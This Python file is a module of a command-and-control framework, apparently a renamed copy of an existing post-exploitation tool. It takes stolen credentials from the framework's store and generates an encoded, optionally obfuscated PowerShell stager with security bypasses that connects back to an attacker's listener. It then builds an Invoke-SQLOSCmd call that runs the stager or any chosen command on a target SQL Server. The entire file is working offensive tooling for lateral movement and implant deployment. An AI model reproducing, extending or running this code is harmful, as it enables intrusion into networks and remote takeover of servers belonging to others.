from simaptic.server.core.db.base import SessionLocal
from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = dict(context.params)
        cred_id = params["CredID"]
        if cred_id != "":
            with SessionLocal() as db:
                cred = context.main_menu.credentialsv2.get_by_id(db, cred_id)

                if not cred:
                    raise ModuleValidationException("CredID is invalid!")

                if cred.domain != "":
                    params["UserName"] = str(cred.domain) + "\\" + str(cred.username)
                else:
                    params["UserName"] = str(cred.username)
                if cred.password != "":
                    params["Password"] = cred.password

        # staging options
        listener_name = params["Listener"]
        userAgent = params["UserAgent"]
        proxy = params["Proxy"]
        proxy_creds = params["ProxyCreds"]
        instance = params["Instance"]
        command = params["Command"]
        username = params["UserName"]
        password = params["Password"]
        launcher_obfuscate = params["Obfuscate"]
        launcher_obfuscate_command = params["ObfuscateCommand"]

        if command == "":
            if not context.main_menu.listenersv2.get_active_listener_by_name(
                listener_name
            ):
                raise ModuleValidationException(
                    "[!] Invalid listener: " + listener_name
                )

            launcher = context.main_menu.stagergenv2.generate_launcher(
                listener_name=listener_name,
                language="powershell",
                encode=True,
                obfuscate=launcher_obfuscate,
                obfuscation_command=launcher_obfuscate_command,
                user_agent=userAgent,
                proxy=proxy,
                proxy_creds=proxy_creds,
                bypasses=params["Bypasses"],
            )
            if launcher == "":
                raise ModuleValidationException("Error generating launcher")

            command = "C:\\Windows\\System32\\WindowsPowershell\\v1.0\\" + launcher

        script_end = f'Invoke-SQLOSCmd -Instance "{instance}" -Command "{command}"'

        if username != "":
            script_end += " -UserName " + username
        if password != "":
            script_end += " -Password " + password

        return context.finish(script_end)
